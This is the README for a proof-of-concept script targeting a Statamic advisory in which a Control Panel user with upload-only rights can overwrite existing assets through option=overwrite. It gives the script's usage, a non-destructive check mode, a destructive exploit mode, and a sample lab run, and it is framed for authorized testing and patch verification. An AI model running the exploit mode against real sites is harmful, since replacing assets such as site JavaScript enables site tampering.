# PoC — GHSA-9jw5-x4cm-8x3h (Statamic asset overwrite with upload-only permission)

`exploit.py` is a dependency-free (standard-library) reproducer. It logs into the Statamic Control Panel
as a low-privilege user whose only asset ability is "upload", runs two controls that prove the user
cannot legitimately change an existing asset, and then shows the `option=overwrite` path accepting the
replacement anyway.

> For authorized testing and defensive verification only. Run against a target you own or are explicitly
> permitted to test. A two-image lab (vulnerable 6.42.0 / patched 6.44.3) is in [`../lab/`](../lab/).

## Usage

```
python3 exploit.py <target-url> -u <email> -p <password> -a <asset-path> [--mode check|exploit] [-f FILE] [-k]
```

`<asset-path>` is the asset's path within the container, e.g. `site.js` or `docs/pricelist.pdf`.

| Mode | What it does |
|------|--------------|
| `check` (default) | **Non-destructive.** Downloads the asset's current bytes and re-uploads the *same* bytes with `option=overwrite`. HTTP 200 → vulnerable (nothing changed); HTTP 403 → patched. Also runs two controls (metadata edit → expect 403, same-name upload without the option → expect 409). |
| `exploit` | Overwrites the asset with `--file` and verifies the served bytes changed. Use only on an asset you are allowed to modify. |

## Example (against the lab, vulnerable 6.42.0)

```console
$ python3 exploit.py http://127.0.0.1:8000 -u uploader@lab.test -p '<pass>' -a site.js --mode check
[*] logging in to the Control Panel as uploader@lab.test
[+] logged in
[*] current site.js: 42 bytes, sha256 3416c1f60590cfb7...
[*] control: edit the asset's metadata (needs 'edit') -> HTTP 403 (user cannot edit this asset, as expected)
[*] control: upload same name without option -> HTTP 409 (file exists)
[+] VULNERABLE: option=overwrite accepted (HTTP 200) for a user who cannot edit the asset
[+] content re-uploaded unchanged, nothing was modified
```

On the patched build the final overwrite returns HTTP 403 and the script reports the target is not
vulnerable.

## Notes

- Re-uploading keeps the existing asset's extension; in `exploit` mode use a replacement file with the
  same extension as the target asset.
- The two controls are part of the evidence: they show the same user and session are correctly denied the
  sibling operations (metadata edit, plain re-upload) while `option=overwrite` is not.
